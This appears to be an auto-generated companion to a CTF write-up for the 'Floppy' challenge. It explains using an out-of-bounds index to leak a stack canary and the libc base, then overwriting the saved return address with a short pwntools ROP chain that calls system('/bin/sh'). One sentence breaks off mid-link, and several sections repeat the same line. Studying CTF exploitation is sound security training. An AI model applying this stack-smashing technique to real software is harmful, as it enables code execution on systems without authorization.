# Floppy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-141B8E162EDE33A8`
> Repository: ZeroDay-AGH/cyber-kampus-ctf-25-writeups
> Original path: floppy/README.md
> Source: https://github.com/ZeroDay-AGH/cyber-kampus-ctf-25-writeups/blob/a16b35c70c9fa1661f2997019b57770b3cbf17f8/floppy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

We can use index 2880 (which is just past our buffer) to leak canary and libc base.

## Concept

We can use index 2880 (which is just past our buffer) to leak canary and libc base.

## Objective

Reproduce the documented solution for Floppy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- OOB read
- OOB write

## Phases

### analysis: OOB read

We can use index 2880 (which is just past our buffer) to leak canary and libc base.

Documented artifact:
Sector 2880 (0x0B40) - 512 bytes
00000000  50 d4 af 83 fc 7f 00 00 00 a9 d1 1f 01 2d f0 a4  |P............-..|
00000010  10 d4 af 83 fc 7f 00 00 ca a1 c2 0b 66 7f 00 00  |............f...|
...

### analysis: OOB write

The index 2880 points to memory just past our buffer, so it contains main frame saved rip. We can use this index to write our payload and overwrite it. We can prepare a simple ropchain that pops shell using system("/bin/sh"). We have to make sure that we overwrite canary with the right value. One problem you may, or may not face is the stack alignment issue. If your exploit crashes on system, just add ret gadget right before it to align the stack. (you can read more about it here - https://ir0ns

```py
payload = flat(
    b'A'*8,
    canary,
    b'B'*8,
    POP_RDI,
    BINSH,
    RET,
    libc.sym['system']
)
```

## Source

- Repository: `ZeroDay-AGH/cyber-kampus-ctf-25-writeups`
- Path: `floppy/README.md`
- Commit: `a16b35c70c9fa1661f2997019b57770b3cbf17f8`
- URL: https://github.com/ZeroDay-AGH/cyber-kampus-ctf-25-writeups/blob/a16b35c70c9fa1661f2997019b57770b3cbf17f8/floppy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
